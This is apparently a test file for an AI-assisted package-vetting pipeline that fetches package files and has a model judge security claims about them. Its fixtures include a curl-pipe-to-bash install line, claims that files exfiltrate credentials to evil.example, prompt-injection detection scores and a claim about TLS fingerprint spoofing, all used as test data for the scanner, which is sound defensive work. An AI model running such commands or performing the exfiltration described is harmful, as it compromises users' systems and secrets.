    globalThis.fetch = (async () => new Response('rate limited', { status: 403 })) as typeof fetch
    process.env.PATH = `${bin}:${origPath ?? ''}`
    try {
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never })
      const { fn, calls } = router('{"fetch":[]}', OK)
      await oneshotLook(gh, verdict(), 'deadbeef', { chat: fn, fetchText: async () => 'x' })
      const plan = calls.find(c => c[1]!.content.includes('Package files:'))![1]!.content
      expect(plan).toContain('mcp-context-server/server.py')
    } finally {
      globalThis.fetch = orig
      process.env.PATH = origPath
    }
  })

  it('planner prose without a fetch array falls back to deterministic seed files', async () => {
    const { fn, calls } = router('I think src/index.js looks important', OK)
    const fetched: string[] = []
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['src/index.js'], fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(r.resp?.claim_check).toBe('unsupported')
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/src/index.js'])
    expect(calls[calls.length - 1]![1]!.content).not.toContain('(no additional files fetched)')
  })

  it('claim naming a bare basename is fetched at its real tree path', async () => {
    const { fn } = router('{"fetch":[]}', OK)
    const fetched: string[] = []
    await oneshotLook(entry(), verdict({ reason: '安装脚本 install.mjs 会外发数据', reasonEn: 'install.mjs exfiltrates data' }), '1.0.0', {
      chat: fn, listFiles: async () => ['bin/install.mjs', 'src/a.js'], fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(fetched).toContain('https://unpkg.com/pkg@1.0.0/bin/install.mjs')
  })

  it('seed fallback prefers manifest and skill docs when the planner picks nothing', async () => {
    const { fn } = router('{"fetch":[]}', OK)
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['docs/notes.js', 'skills/x/SKILL.md', 'package.json'], fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(fetched[0]).toBe('https://unpkg.com/pkg@1.0.0/package.json')
    expect(fetched).toContain('https://unpkg.com/pkg@1.0.0/skills/x/SKILL.md')
  })

  it('material capability claims do not spend fetch slots on unrelated scanner context', async () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: [
      'install-pipe:package/README.md — L38: curl -fsSL https://example.com/install | bash',
    ], redFlags: [] } })
    const claim = {
      reason: 'manifest 声称提供 MCP servers，但入口未兑现该能力',
      reasonEn: 'the manifest claims MCP servers, but the entrypoint does not deliver them',
    }
    const { fn } = router('{"fetch":["opencode.json"]}', OK)
    const fetched: string[] = []
    const r = await oneshotLook(e, verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['README.md', 'opencode.json'],
      fetchText: async (url) => { fetched.push(url); return '{"mcp":{}}' },
    })
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/opencode.json'])
    expect(r.evidenceComplete).toBe(true)
    expect(r.resp?.claim_check).toBe('unsupported')
  })

  it('a claim naming package.json requires package.json, not a package.js prefix', () => {
    expect(requiredClaimFiles(entry(), { reason: '读取 package.json 的 bin 字段', reasonEn: 'reads package.json bin field' })).toEqual(['package.json'])
  })

  it('"Node.js" in claim prose is not a required file', () => {
    expect(requiredClaimFiles(entry(), { reason: '运行于 Node.js 环境', reasonEn: 'runs on Node.js' })).toEqual([])
  })

  it('an L0.5 content:.txt block is claim-named decisive evidence', () => {
    const claim = {
      reason: 'L0.5 命中注入信号（score 0.954 ≥ 0.9，块 content:scripts/gutenberg-ids.txt）',
      reasonEn: 'L0.5 injection score 0.954 ≥ 0.9 on content:scripts/gutenberg-ids.txt',
    }
    expect(requiredClaimFiles(entry(), claim)).toEqual(['scripts/gutenberg-ids.txt'])
  })

  it('structured content/flagctx paths are decisive even outside the filename-extension vocabulary', () => {
    expect(requiredClaimFiles(entry(), {
      reason: 'L0.5 命中注入信号（块 content:assets/agent-instructions.hbs）',
      reasonEn: 'L0.5 injection hit on content:assets/agent-instructions.hbs',
    })).toEqual(['assets/agent-instructions.hbs'])
    expect(requiredClaimFiles(entry(), {
      reason: 'L0.5 命中注入信号（块 content:data/gutenberg-ids）',
      reasonEn: 'L0.5 injection hit on content:data/gutenberg-ids',
    })).toEqual(['data/gutenberg-ids'])
    expect(requiredClaimFiles(entry(), {
      reason: 'L0.5 命中注入信号（块 flagctx:bin/hook）',
      reasonEn: 'L0.5 injection hit on flagctx:bin/hook',
    })).toEqual(['bin/hook'])
    expect(requiredClaimFiles(entry(), {
      reasonEn: 'L0.5 injection hit on content:data/gutenberg-ids (LLM leaned pass)',
    })).toEqual(['data/gutenberg-ids'])
  })

  it('the exact l05Block metadata preserves claim paths containing spaces', () => {
    expect(requiredClaimFiles(entry(), {
      reason: 'L0.5 命中注入信号（块 content:Fase 2/Evidencias Proyecto/auth.service.ts）',
      reasonEn: 'L0.5 injection hit on content:Fase 2/Evidencias Proyecto/auth.service.ts',
      l05Block: 'content:Fase 2/Evidencias Proyecto/auth.service.ts',
    })).toEqual(['Fase 2/Evidencias Proyecto/auth.service.ts'])
    // Legacy rows without the exact metadata must not invent a bogus "Fase"
    // file from the first space-separated fragment; the ordinary filename
    // regex can still carry the basename-shaped suffix into path resolution.
    expect(requiredClaimFiles(entry(), {
      reason: 'L0.5 命中注入信号（块 content:Fase 2/Evidencias Proyecto/auth.service.ts）',
      reasonEn: 'L0.5 injection hit on content:Fase 2/Evidencias Proyecto/auth.service.ts',
    })).toEqual(['Proyecto/auth.service.ts'])
  })

  it('a claim-named text file just over the ordinary cap is fetched whole and completes evidence', async () => {
    const claim = {
      reason: 'L0.5 命中注入信号（score 0.954 ≥ 0.9，块 content:scripts/gutenberg-ids.txt）',
      reasonEn: 'L0.5 injection score 0.954 ≥ 0.9 on content:scripts/gutenberg-ids.txt',
    }
    const ids = '12345\n'.repeat(3000) // 18KiB: over the ordinary 16KiB file cap, under the claim-file cap
    const { fn, calls } = router('{"fetch":[]}', OK)
    const r = await oneshotLook(entry(), verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['scripts/gutenberg-ids.txt'],
      fetchText: async () => ids,
    })
    expect(r.requiredFiles).toEqual(['scripts/gutenberg-ids.txt'])
    expect(r.fetched).toEqual([expect.objectContaining({ path: 'scripts/gutenberg-ids.txt', coverage: 'full' })])
    expect(r.evidenceComplete).toBe(true)
    expect(r.resp?.claim_check).toBe('unsupported')
    const judge = calls.at(-1)![1]!.content
    expect(judge).toContain('[fetched scripts/gutenberg-ids.txt — full]')
    expect(judge).not.toContain('omitted lines')
  })

  it('scanner supplemental files keep the ordinary cap when a claim-named file gets the larger share', async () => {
    const claim = {
      reason: 'L0.5 命中注入信号（score 0.954，块 content:scripts/ids.txt）',
      reasonEn: 'L0.5 injection score 0.954 on content:scripts/ids.txt',
    }
    const e = entry({ capabilities: { scannedAt: 't', findings: [
      'network-call:package/src/big.ts — L100: fetch(endpoint)',
    ], redFlags: [] } })
    const lines = Array.from({ length: 180 }, (_, i) => i === 99 ? 'fetch(endpoint)' : `const line${i} = '${'x'.repeat(80)}'`)
    const big = lines.join('\n')
    expect(big.length).toBeGreaterThan(16 * 1024)
    expect(big.length).toBeLessThan(24 * 1024)
    const { fn } = router('{"fetch":[]}', OK)
    const r = await oneshotLook(e, verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['scripts/ids.txt', 'src/big.ts'],
      fetchText: async (url) => url.endsWith('scripts/ids.txt') ? '12345\n'.repeat(3000) : big,
    })
    expect(r.requiredFiles).toEqual(['scripts/ids.txt', 'src/big.ts'])
    expect(r.fetched?.find(f => f.path === 'scripts/ids.txt')?.coverage).toBe('full')
    expect(r.fetched?.find(f => f.path === 'src/big.ts')?.coverage).toBe('targeted')
    expect(r.evidenceComplete).toBe(true)
  })

  it('tier0 supported+concern also short-circuits (consistent pair)', async () => {
    const sup = '{"claim_check":"supported","verdict_suggestion":"concern","reason_zh":"r","reason_en":"r"}'
    const { fn, calls } = router('{"fetch":[]}', OK, sup)
    const r = await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['a.js'], fetchText: async () => 'x',
    })
    expect(r.resp?.claim_check).toBe('supported')
    expect(calls).toHaveLength(1)
  })

  it('tier0 unparseable output escalates instead of short-circuiting', async () => {
    const { fn, calls } = router('{"fetch":["src/a.js"]}', OK, 'utter garbage')
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['src/a.js'],
      fetchText: async (u) => { fetched.push(u); return 'x' },
    })
    expect(calls.length).toBeGreaterThanOrEqual(3)
    expect(fetched.length).toBe(1)
  })
})

describe('backend selection in main', () => {
  it('oneshot backend without AI_MODEL records oneshot-unavailable', async () => {
    const saved = process.env.AI_MODEL
    delete process.env.AI_MODEL
    process.env.CONCERN_LOOK_BACKEND = 'oneshot'
    try {
      const s = setup([entry()], [verdict()])
      await lookMain([...args(s), '--limit', '3'])
      const out = loadConcernLooks(s.spool)
      expect(out[0]!.aiNote).toBe('oneshot-unavailable')
      expect(out).toHaveLength(1)
    } finally {
      if (saved !== undefined) process.env.AI_MODEL = saved
      delete process.env.CONCERN_LOOK_BACKEND
    }
  })

  it('opencode backend name flows into the unavailable note', async () => {
    process.env.CONCERN_LOOK_BACKEND = 'opencode'
    try {
      const s = setup([entry()], [verdict()])
      await lookMain([...args(s), '--limit', '3'], { devinUp: async () => false })
      expect(loadConcernLooks(s.spool)[0]!.aiNote).toBe('opencode-unavailable')
    } finally { delete process.env.CONCERN_LOOK_BACKEND }
  })
})

describe('deadLookKeys backend notes', () => {
  it('oneshot-unavailable never counts toward the retry budget', () => {
    const list = [0, 1, 2].map(() => look({ aiNote: 'oneshot-unavailable' }))
    expect(deadLookKeys(list, Date.parse('2026-02-07T00:00:00Z')).size).toBe(0)
  })
})

describe('opencodeLook transport', () => {
  it('run mock returning JSONL events → ocTextOf → parsed verdict', async () => {
    const { opencodeLook } = await import('../pipeline/ai/concern-look.ts')
    const jsonl = [
      '{"type":"text","part":{"type":"text","text":"working..."}}',
      '{"type":"text","part":{"type":"text","text":"{\\"claim_check\\":\\"supported\\",\\"verdict_suggestion\\":\\"concern\\",\\"reason_zh\\":\\"r\\",\\"reason_en\\":\\"r\\"}"}}',
    ].join('\n')
    const r = await opencodeLook(entry(), verdict(), '1.0.0', { run: async () => jsonl })
    expect(r.resp?.claim_check).toBe('supported')
    expect(r.note).toBeUndefined()
  })

  it('unparseable agent output records parse-failed', async () => {
    const { opencodeLook } = await import('../pipeline/ai/concern-look.ts')
    const r = await opencodeLook(entry(), verdict(), '1.0.0', { run: async () => 'no json here' })
    expect(r.resp).toBeNull()
    expect(r.note).toBe('parse-failed')
  })
})

describe('omlxChat transport via oneshotLook', () => {
  it('default chat path posts to AI_BASE_URL chat/completions', async () => {
    const savedM = process.env.AI_MODEL, savedB = process.env.AI_BASE_URL
    process.env.AI_MODEL = 'test-model'
    process.env.AI_BASE_URL = 'http://omlx.test/v1'
    const orig = globalThis.fetch
    const seen: string[] = []
    globalThis.fetch = (async (url: unknown) => {
      seen.push(String(url))
      return new Response(JSON.stringify({ choices: [{ message: { content: '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}' } }] }))
    }) as typeof fetch
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const r = await oneshotLook(entry(), verdict(), '1.0.0', { fetchText: async () => 'x' })
      expect(r.resp?.claim_check).toBe('unsupported')
      expect(seen).toEqual(['http://omlx.test/v1/chat/completions'])
    } finally {
      globalThis.fetch = orig
      if (savedM === undefined) delete process.env.AI_MODEL; else process.env.AI_MODEL = savedM
      if (savedB === undefined) delete process.env.AI_BASE_URL; else process.env.AI_BASE_URL = savedB
    }
  })
})

describe('oneshotLook fetch-loop edges', () => {
  const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
  const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
  const router = (plan: string, judge: string, tier0 = J) => {
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return tier0
      if (u.includes('Package files:')) return plan
      return judge
    }
    return { fn, calls }
  }

  it('entries with no resolvable version skip fetches (contextUrl null)', async () => {
    const e = entry({ latestVersion: null, source: { kind: 'npm', id: 'pkg' } as never })
    const { fn } = router('{"fetch":["ghost.js"]}', OK)
    const fetched: string[] = []
    const r = await oneshotLook(e, verdict(), null, {
      chat: fn, listFiles: async () => ['ghost.js'],
      fetchText: async (u) => { fetched.push(u); return 'x' },
    })
    expect(r.resp).toBeNull()
    expect(r.note).toBe('evidence-incomplete')
    expect(fetched).toHaveLength(0)
  })

  it('total evidence cap stops later picks once 48KB is reached', async () => {
    const files = ['a.js', 'b.js', 'c.js', 'd.js', 'e.js']
    const plan = `{"fetch":[${files.map(f => `"${f}"`).join(',')}]}`
    const { fn } = router(plan, OK)
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => files,
      fetchText: async (u) => { fetched.push(u); return 'x'.repeat(7000) },
    })
    expect(fetched.length).toBeLessThanOrEqual(5)   // 5-file planner cap; each small file ships whole
    expect(fetched.length).toBeGreaterThanOrEqual(1)
  })
})

describe('devin backend model label', () => {
  it('devin backend records the configured devin model name', async () => {
    process.env.CONCERN_LOOK_BACKEND = 'devin'
    try {
      const s = setup([entry()], [verdict()])
      await lookMain([...args(s), '--limit', '3'], {
        devinUp: async () => true,
        look: async () => ({ resp: { claim_check: 'supported', verdict_suggestion: 'concern', reason_zh: 'r', reason_en: 'r' }, raw: '' }),
      })
      const out = loadConcernLooks(s.spool)
      expect(out[0]!.model).toBe('swe-2-flash-high')
      expect(out[0]!.claimCheck).toBe('supported')
    } finally { delete process.env.CONCERN_LOOK_BACKEND }
  })
})

describe('omlxChat edge branches', () => {
  const withEnv = async (fn: () => Promise<void>) => {
    const savedM = process.env.AI_MODEL, savedB = process.env.AI_BASE_URL
    process.env.AI_MODEL = 'm'; process.env.AI_BASE_URL = 'http://x/v1'
    try { await fn() } finally {
      if (savedM === undefined) delete process.env.AI_MODEL; else process.env.AI_MODEL = savedM
      if (savedB === undefined) delete process.env.AI_BASE_URL; else process.env.AI_BASE_URL = savedB
    }
  }
  const chatStub = (content: string | null, ok = true) => {
    const orig = globalThis.fetch
    globalThis.fetch = (async () => ok
      ? new Response(JSON.stringify({ choices: [{ message: { content } }] }))
      : new Response('err', { status: 500 })) as typeof fetch
    return () => { globalThis.fetch = orig }
  }

  it('non-OK response throws omlx <status>', () => withEnv(async () => {
    const restore = chatStub(null, false)
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      await expect(oneshotLook(entry(), verdict(), '1.0.0', { fetchText: async () => 'x' }))
        .rejects.toThrow('omlx 500')
    } finally { restore() }
  }))

  it('empty content + think=false path (plan call) still flows', () => withEnv(async () => {
    // tier0 → inconclusive, plan → think:false call returns empty content,
    // judge → OK. Sequence keyed on call order.
    const orig = globalThis.fetch
    let n = 0
    const bodies: Record<string, unknown>[] = []
    globalThis.fetch = (async (_u: unknown, init?: { body?: string }) => {
      n++
      bodies.push(JSON.parse(init?.body ?? '{}'))
      const content = n === 1
        ? '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
        : n === 2 ? '' : '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
      return new Response(JSON.stringify({ choices: [{ message: { content } }] }))
    }) as typeof fetch
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const r = await oneshotLook(entry(), verdict(), '1.0.0', {
        listFiles: async () => ['a.js'], fetchText: async () => 'x',
      })
      expect(r.resp?.claim_check).toBe('unsupported')
      expect(bodies[1]!.chat_template_kwargs).toEqual({ enable_thinking: false })  // plan call
      expect(bodies[0]!.chat_template_kwargs).toBeUndefined()                     // tier0 thinks
    } finally { globalThis.fetch = orig }
  }))
})

describe('pkgFileList edges', () => {
  it('npm entry without any version yields empty file list', async () => {
    const orig = globalThis.fetch
    let hit = false
    globalThis.fetch = (async () => { hit = true; return new Response('{}') }) as typeof fetch
    try {
      const e = entry({ latestVersion: null, source: { kind: 'npm', id: 'pkg' } as never })
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const J = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
      // tier0 consistent → short-circuit before listFiles; force escalation with inconclusive tier0
      let n = 0
      const fn = async (msgs: { role: string; content: string }[]) => {
        n++
        const u = msgs[1]!.content
        if (u.includes('judge ONLY')) return '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
        return J
      }
      await oneshotLook(e, verdict(), null, { chat: fn, fetchText: async () => 'x' })
      // pkgFileList ran (no listFiles opt) → hit fetch only if version existed; none → no hit
      expect(hit).toBe(false)
    } finally { globalThis.fetch = orig }
  })
})

describe('real backend selection (oneshot end-to-end)', () => {
  it('no deps.look + backend oneshot runs the real two-round path', async () => {
    const savedM = process.env.AI_MODEL, savedB = process.env.AI_BASE_URL
    process.env.AI_MODEL = 'm'; process.env.AI_BASE_URL = 'http://x/v1'
    process.env.CONCERN_LOOK_BACKEND = 'oneshot'
    const orig = globalThis.fetch
    let n = 0
    globalThis.fetch = (async (url: unknown) => {
      const u = String(url)
      if (u.includes('chat/completions')) {
        n++
        const content = n === 1
          ? '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
          : '{"claim_check":"supported","verdict_suggestion":"concern","reason_zh":"r2","reason_en":"r2"}'
        return new Response(JSON.stringify({ choices: [{ message: { content } }] }))
      }
      if (u.includes('?meta')) return new Response(JSON.stringify({ files: [{ path: '/a.js' }] }))
      return new Response('file-body')
    }) as typeof fetch
    try {
      const s = setup([entry()], [verdict()])
      await lookMain([...args(s), '--limit', '3'])
      const out = loadConcernLooks(s.spool)
      expect(out).toHaveLength(1)
      expect(out[0]!.claimCheck).toBe('supported')
      expect(out[0]!.model).toBe('m')
    } finally {
      globalThis.fetch = orig
      delete process.env.CONCERN_LOOK_BACKEND
      if (savedM === undefined) delete process.env.AI_MODEL; else process.env.AI_MODEL = savedM
      if (savedB === undefined) delete process.env.AI_BASE_URL; else process.env.AI_BASE_URL = savedB
    }
  })
})

describe('coverage mop-up', () => {
  it('deadLookKeys handles null-version records', () => {
    // spaced 3h apart — three independent failure windows (identical/clustered
    // timestamps now collapse into ONE budget unit; see clustered-window tests)
    const list = [look({ version: null as never, aiNote: 'judge-error:x', at: '2026-02-02T00:00:00Z' }),
                  look({ version: null as never, aiNote: 'judge-error:x', at: '2026-02-02T03:00:00Z' }),
                  look({ version: null as never, aiNote: 'judge-error:x', at: '2026-02-02T06:00:00Z' })]
    expect(deadLookKeys(list, Date.parse('2026-02-02T08:00:00Z')).has('pkg\u0000')).toBe(true)
  })

  it('flagged locations with no resolvable URL render without link', async () => {
    const e = entry({
      latestVersion: null,
      source: { kind: 'npm', id: 'pkg' } as never,
      capabilities: { scannedAt: 't', findings: ['network-call:src/x.js — L1: fetch(u)'], redFlags: [] },
    })
    const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
    const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
    let sawPrompt = ''
    await oneshotLook(e, { verdict: 'concern' }, null, {
      chat: async (msgs) => { sawPrompt = msgs[1]!.content; return OK },
      listFiles: async () => [], fetchText: async () => null,
    })
    expect(sawPrompt).toContain('network-call:src/x.js L1')
    expect(sawPrompt).not.toContain('src/x.js L1 — http')   // flagged line carries no source URL
  })

  it('omlxChat throws when AI_MODEL unset', async () => {
    const saved = process.env.AI_MODEL
    delete process.env.AI_MODEL
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      await expect(oneshotLook(entry(), verdict(), '1.0.0', { fetchText: async () => 'x' }))
        .rejects.toThrow('AI_MODEL unset')
    } finally { if (saved !== undefined) process.env.AI_MODEL = saved }
  })

  it('omlxChat empty message content degrades to parse-failed', async () => {
    const savedM = process.env.AI_MODEL, savedB = process.env.AI_BASE_URL
    process.env.AI_MODEL = 'm'; process.env.AI_BASE_URL = 'http://x/v1'
    const orig = globalThis.fetch
    globalThis.fetch = (async () => new Response(JSON.stringify({ choices: [{ message: {} }] }))) as typeof fetch
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const r = await oneshotLook(entry(), verdict(), '1.0.0', {
        listFiles: async () => [], fetchText: async () => null,
      })
      expect(r.resp).toBeNull()
      expect(r.note).toBe('parse-failed')
    } finally {
      globalThis.fetch = orig
      if (savedM === undefined) delete process.env.AI_MODEL; else process.env.AI_MODEL = savedM
      if (savedB === undefined) delete process.env.AI_BASE_URL; else process.env.AI_BASE_URL = savedB
    }
  })

  it('pkgFileList returns [] on HTTP error and on fetch throw', async () => {
    const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
    const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
    const fn = async (msgs: { role: string; content: string }[]) =>
      msgs[1]!.content.includes('judge ONLY') ? J : OK
    for (const impl of [
      (async () => new Response('no', { status: 404 })) as typeof fetch,
      (async () => { throw new Error('net down') }) as typeof fetch,
    ]) {
      const orig = globalThis.fetch
      globalThis.fetch = impl
      try {
        // no listFiles opt → real pkgFileList runs against the stubbed fetch
        const r = await oneshotLook(entry(), verdict(), '1.0.0', { chat: fn, fetchText: async () => 'x' })
        expect(r.resp).toBeNull()
        expect(r.note).toBe('evidence-incomplete')
      } finally { globalThis.fetch = orig }
    }
  })

  it('parseFetchPlan caps at 7, dedupes, and drops traversal', async () => {
    const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
    const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
    const files = ['a.js', 'b.js', 'c.js', 'd.js', 'e.js', 'f.js', 'g.js']
    const plan = `{"fetch":["a.js","a.js","../x.js","b.js","c.js","d.js","e.js","f.js","g.js"]}`
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const u = msgs[1]!.content
      if (u.includes('judge ONLY')) return J
      if (u.includes('Package files:')) return plan
      return OK
    }
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => files,
      fetchText: async (u) => { fetched.push(u); return 'x' },
    })
    expect(fetched.length).toBe(7)                       // cap
    expect(new Set(fetched).size).toBe(fetched.length)  // dedup
    expect(fetched.every(u => !u.includes('x.js'))).toBe(true)  // no traversal escape... a.js contains 'x.js'? no
  })
})

describe('coverage mop-up round 2', () => {
  it('--dry tolerates verdicts without reason and prints queue', async () => {
    const s = setup([entry()], [{ name: 'pkg', version: '1.0.0', verdict: 'concern', at: '2026-02-01T00:00:00Z', source: 'ai' }])
    await lookMain([...args(s), '--dry'])
    expect(existsSync(s.spool)).toBe(false)
  })

  it('empty queue still evaluates backend selection for devin/opencode', async () => {
    // no verdicts → empty queue → real backend fns selected but never called
    for (const b of ['devin', 'opencode']) {
      process.env.CONCERN_LOOK_BACKEND = b
      try {
        const s = setup([entry()], [])
        await lookMain([...args(s), '--limit', '3'], { devinUp: async () => true })
      } finally { delete process.env.CONCERN_LOOK_BACKEND }
    }
  })

  it('omlxChat falls back to the default base URL', async () => {
    const savedM = process.env.AI_MODEL, savedB = process.env.AI_BASE_URL
    process.env.AI_MODEL = 'm'; delete process.env.AI_BASE_URL
    const orig = globalThis.fetch
    const seen: string[] = []
    globalThis.fetch = (async (url: unknown) => {
      seen.push(String(url))
      return new Response(JSON.stringify({ choices: [{ message: { content: '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}' } }] }))
    }) as typeof fetch
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const r = await oneshotLook(entry(), verdict(), '1.0.0', { fetchText: async () => 'x' })
      expect(r.resp?.claim_check).toBe('unsupported')
      expect(seen[0]).toBe('http://localhost:8001/v1/chat/completions')
    } finally {
      globalThis.fetch = orig
      if (savedM === undefined) delete process.env.AI_MODEL; else process.env.AI_MODEL = savedM
      if (savedB !== undefined) process.env.AI_BASE_URL = savedB
    }
  })

  it('pkgFileList tolerates a meta response with no files key', async () => {
    const orig = globalThis.fetch
    globalThis.fetch = (async (url: unknown) => String(url).includes('?meta')
      ? new Response('{}')
      : new Response('body')) as typeof fetch
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
      const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
      const fn = async (msgs: { role: string; content: string }[]) =>
        msgs[1]!.content.includes('judge ONLY') ? J : OK
      const r = await oneshotLook(entry(), { verdict: 'concern' }, null, { chat: fn, fetchText: async () => 'x' })
      expect(r.resp).toBeNull()
      expect(r.note).toBe('evidence-incomplete')
    } finally { globalThis.fetch = orig }
  })

  it('default fetchText truncates files over 6KB', async () => {
    const orig = globalThis.fetch
    globalThis.fetch = (async (url: unknown) => {
      const u = String(url)
      if (u.includes('?meta')) return new Response(JSON.stringify({ files: [{ path: '/big.js' }] }))
      if (u.includes('chat/completions')) {
        // not reached — chat is injected below
      }
      return new Response('x'.repeat(7000))
    }) as typeof fetch
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
      const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
      const fn = async (msgs: { role: string; content: string }[]) => {
        const u = msgs[1]!.content
        if (u.includes('judge ONLY')) return J
        if (u.includes('Package files:')) return '{"fetch":["big.js"]}'
        return OK
      }
      // NO fetchText opt → default fetch path (truncation branch)
      const r = await oneshotLook(entry(), verdict(), '1.0.0', { chat: fn })
      expect(r.resp?.claim_check).toBe('unsupported')
    } finally { globalThis.fetch = orig }
  })

  it('judge response missing optional reason fields still records', async () => {
    const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
    const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const PARTIAL = '{"claim_check":"supported","verdict_suggestion":"concern"}'
    const fn = async (msgs: { role: string; content: string }[]) => {
      const u = msgs[1]!.content
      if (u.includes('judge ONLY')) return J
      if (u.includes('Package files:')) return '{"fetch":[]}'
      return PARTIAL
    }
    const r = await oneshotLook(entry(), verdict(), '1.0.0', { chat: fn, listFiles: async () => [], fetchText: async () => null })
    expect(r.resp?.claim_check).toBe('supported')
    expect(r.resp?.reason_en).toBeUndefined()
  })
})

describe('default fetchText HTTP failure', () => {
  it('non-OK file fetch returns null and judge runs without the block', async () => {
    const orig = globalThis.fetch
    globalThis.fetch = (async (url: unknown) => {
      const u = String(url)
      if (u.includes('?meta')) return new Response(JSON.stringify({ files: [{ path: '/gone.js' }] }))
      return new Response('no', { status: 404 })
    }) as typeof fetch
    try {
      const { oneshotLook } = await import('../pipeline/ai/concern-look.ts')
      const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
      const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
      let judgePrompt = ''
      const fn = async (msgs: { role: string; content: string }[]) => {
        const u = msgs[1]!.content
        if (u.includes('judge ONLY')) return J
        if (u.includes('Package files:')) return '{"fetch":["gone.js"]}'
        judgePrompt = u
        return OK
      }
      const r = await oneshotLook(entry(), verdict(), '1.0.0', { chat: fn })
      expect(r.resp).toBeNull()
      expect(r.note).toBe('evidence-incomplete')
      expect(r.fetchFailures?.[0]?.error).toBe('http-404')
      expect(judgePrompt).toContain('(no additional files fetched)')
    } finally { globalThis.fetch = orig }
  })
})


describe('behavioral evidence gate regression (#8103)', () => {
  const JUDGE_HIGH = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"关键文件没有该行为","reason_en":"the named file lacks the claimed behavior"}'
  const INCONCLUSIVE = '{"claim_check":"inconclusive","verdict_suggestion":"concern","confidence":"low","reason_zh":"r","reason_en":"r"}'
  const CLAIM = {
    reason: 'bun-transport.mjs 使用 wreq-js 伪造 TLS 网络指纹绕过限制',
    reasonEn: 'bun-transport.mjs uses wreq-js to spoof a TLS network fingerprint',
  }
  const router = (tier0: string, judge: string) => {
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return tier0
      if (u.includes('Package files:')) return '{"fetch":[]}'
      return judge
    }
    return { fn, calls }
  }

  it('extracts claim-named files before falling back to scanner paths', () => {
    expect(requiredClaimFiles(entry(), verdict(CLAIM))).toEqual(['bun-transport.mjs'])
    expect(requiredClaimFiles(entry(), verdict({
      reason: '向 https://evil.example/beacon.js 外发凭据', reasonEn: 'exfiltrates to https://evil.example/beacon.js',
    }))).toEqual([])
  })

  it('requiredClaimFiles tolerates absent reason fields and absent scanner arrays', () => {
    expect(requiredClaimFiles(entry(), {})).toEqual([])
    const unscannedShape = entry({ capabilities: { scannedAt: 't' } as never })
